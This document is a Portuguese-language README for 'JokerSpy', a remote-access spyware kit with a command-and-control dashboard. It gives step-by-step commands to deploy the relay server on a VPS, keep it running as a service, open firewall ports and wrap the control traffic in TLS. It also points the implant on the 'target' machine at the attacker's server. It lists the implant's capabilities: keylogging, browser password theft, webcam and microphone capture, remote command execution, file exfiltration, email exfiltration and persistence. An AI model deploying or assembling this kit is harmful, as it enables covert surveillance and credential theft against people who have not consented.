# JokerSpy - Dashboard C2 com Acesso Remoto

## ARQUITETURA

```
[ALVO] start.py ──WebSocket──> [VPS] relay_server.py <──WebSocket── [OPERADOR] dashboard.html
```

- **relay_server.py** - Roda na VPS. Relay WebSocket na porta 8765. Conecta alvos ao dashboard.
- **start.py** - Roda no alvo. Faz stream de tela, executa comandos, webcam, audio.
- **dashboard.html** - Abre no navegador do operador. Interface de controle.

---

## DEPLOY NA VPS (PASSO A PASSO)

### 1. Requisitos da VPS

- Linux (Ubuntu/Debian recomendado) ou Windows Server
- Python 3.10+
- Porta **8765** liberada no firewall

### 2. Subir o Relay Server na VPS

```bash
# Conectar na VPS via SSH
ssh root@SEU_IP_VPS

# Instalar Python e pip
apt update && apt install python3 python3-pip -y

# Criar pasta do projeto
mkdir /opt/jokerspy && cd /opt/jokerspy

# Copiar o relay_server.py para a VPS (do seu PC local)
# Em outro terminal local:
scp relay_server.py root@SEU_IP_VPS:/opt/jokerspy/

# Na VPS, instalar dependencia
pip3 install websockets

# Rodar o relay
python3 relay_server.py
```

### 3. Rodar em background (producao)

```bash
# Opcao 1: screen
screen -S jokerspy
python3 relay_server.py
# Ctrl+A, D para desanexar

# Opcao 2: systemd (recomendado)
cat > /etc/systemd/system/jokerspy.service << 'EOF'
[Unit]
Description=JokerSpy Relay Server
After=network.target

[Service]
Type=simple
ExecStart=/usr/bin/python3 /opt/jokerspy/relay_server.py
Restart=always
RestartSec=5

[Install]
WantedBy=multi-user.target
EOF

systemctl daemon-reload
systemctl enable jokerspy
systemctl start jokerspy
systemctl status jokerspy
```

### 4. Liberar porta no firewall

```bash
# UFW (Ubuntu)
ufw allow 8765/tcp

# iptables
iptables -A INPUT -p tcp --dport 8765 -j ACCEPT

# Se usar provedor cloud (AWS, Azure, Oracle, etc):
# Liberar porta 8765 TCP no Security Group / Network Rules
```

### 5. Configurar o Alvo (start.py)

No arquivo `start.py`, alterar o IP do relay de localhost para o IP da VPS:

```python
# ANTES (localhost)
relay_url = "ws://localhost:8765"

# DEPOIS (VPS)
relay_url = "ws://SEU_IP_VPS:8765"
```

### 6. Configurar o Dashboard (dashboard.html)

No arquivo `dashboard.html`, alterar o IP do WebSocket:

```javascript
// ANTES (localhost)
const socketUrl = 'ws://localhost:8765';

// DEPOIS (VPS)
const socketUrl = 'ws://SEU_IP_VPS:8765';
```

### 7. Abrir o Dashboard

Basta abrir o `dashboard.html` no navegador do operador. Nao precisa de servidor web.

```
Arquivo > Abrir > dashboard.html
```

---

## FUNCIONALIDADES DO DASHBOARD

| Funcao | Descricao |
|--------|-----------|
| **Tela ao Vivo** | Stream da tela do alvo em tempo real (baixa/media/maxima qualidade) |
| **Controle Remoto** | Mouse + teclado - controla o alvo como se estivesse na frente |
| **Webcam** | Ativa webcam e microfone do alvo em tempo real |
| **Terminal** | Executa qualquer comando cmd.exe no alvo |
| **Explorador de Arquivos** | Navega pastas e baixa arquivos (ate 1GB) |
| **Processos** | Lista todos os processos e apps abertos |
| **Mensagem** | Envia popup dark mode com emojis e niveis de alerta |
| **Abrir URL** | Abre URLs no navegador do alvo (multiplas abas) |
| **Bloquear** | Bloqueia a tela do alvo (Win+L) |
| **Blackout** | Desliga o monitor do alvo |
| **Desligar/Reiniciar** | Desliga ou reinicia o computador do alvo |

---

## FUNCIONALIDADES DO KEYLOGGER (start.py)

- Captura de teclas em tempo real
- Screenshots automaticos
- Captura de clipboard
- Extracao de senhas dos navegadores
- Envio automatico por email
- Criptografia RSA
- Persistencia (servico do Windows, auto-reinicio)
- Dados salvos em `C:\op`

---

## INSTALACAO NO ALVO

```cmd
pip install -r requirements.txt
python start.py local
```

### Dependencias (requirements.txt)

```
keyboard>=0.13.5
pywin32>=311
Pillow>=10.0.0
psutil>=5.9.0
pycryptodomex>=3.23.0
requests>=2.31.0
websockets>=12.0
mss>=9.0.0
opencv-python>=4.8.0
sounddevice>=0.4.6
numpy>=1.24.0
```

---

## PORTAS E CONEXOES

| Componente | Porta | Protocolo | Direcao |
|------------|-------|-----------|---------|
| Relay Server | 8765 | WebSocket (TCP) | Entrada |
| Alvo (start.py) | - | WebSocket | Saida para VPS:8765 |
| Dashboard | - | WebSocket | Saida para VPS:8765 |

---

## SEGURANCA - SSL/WSS (PRODUCAO)

Existem 3 opcoes para a conexao WebSocket:

### Opcao 1: Sem SSL (ws://) - Padrao atual

Funciona direto, sem configuracao extra. Ideal para testes e localhost.
O trafego **nao e criptografado** - em redes publicas, dados podem ser interceptados.

```
ws://SEU_IP_VPS:8765
```

### Opcao 2: Certificado auto-assinado (gratis, sem dominio)

Funciona com IP direto, sem precisar comprar dominio. Gera o certificado na propria VPS.
A conexao fica criptografada. O navegador mostra aviso de "nao seguro" no dashboard,
basta clicar "Avancado > Continuar" uma vez.

```bash
# Gerar certificado auto-assinado na VPS (valido por 365 dias)
openssl req -x509 -nodes -days 365 -newkey rsa:2048 \
  -keyout /opt/jokerspy/key.pem \
  -out /opt/jokerspy/cert.pem \
  -subj "/CN=SEU_IP_VPS"
```

Alterar o `relay_server.py`:
```python
import ssl

ssl_context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
ssl_context.load_cert_chain('/opt/jokerspy/cert.pem', '/opt/jokerspy/key.pem')

# Na funcao main(), trocar a linha do serve:
async with websockets.serve(handler, "0.0.0.0", 8765, ssl=ssl_context, max_size=2 * 1024 * 1024 * 1024):
```

Alterar no `dashboard.html` e `start.py`:
```
# ANTES
ws://SEU_IP_VPS:8765

# DEPOIS
wss://SEU_IP_VPS:8765
```

### Opcao 3: Let's Encrypt (gratis, precisa de dominio)

Se voce tiver um dominio (ex: painel.seusite.com) apontando para a VPS,
o Certbot gera certificado SSL gratuito reconhecido por todos os navegadores.
Sem aviso de "nao seguro".

```bash
# Instalar certbot
apt install certbot -y

# Gerar certificado (a porta 80 precisa estar livre)
certbot certonly --standalone -d seudominio.com

# Os certificados ficam em:
# /etc/letsencrypt/live/seudominio.com/fullchain.pem
# /etc/letsencrypt/live/seudominio.com/privkey.pem
```

Alterar o `relay_server.py`:
```python
import ssl

ssl_context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
ssl_context.load_cert_chain(
    '/etc/letsencrypt/live/seudominio.com/fullchain.pem',
    '/etc/letsencrypt/live/seudominio.com/privkey.pem'
)

async with websockets.serve(handler, "0.0.0.0", 8765, ssl=ssl_context, max_size=2 * 1024 * 1024 * 1024):
```

Alterar no `dashboard.html` e `start.py`:
```
wss://seudominio.com:8765
```

```bash
# Renovar automaticamente (Let's Encrypt expira a cada 90 dias)
crontab -e
# Adicionar:
0 3 * * * certbot renew --quiet && systemctl restart jokerspy
```

### Qual escolher?

| Opcao | Custo | Dominio | Criptografia | Aviso no navegador |
|-------|-------|---------|-------------|-------------------|
| Sem SSL | Gratis | Nao | Nenhuma | Nao |
| Auto-assinado | Gratis | Nao | Total | Sim (1 vez) |
| Let's Encrypt | Gratis | Sim | Total | Nao |

---

## REMOCAO

```cmd
python uninstall.py
```

Remove todos os servicos, registros e arquivos do alvo.
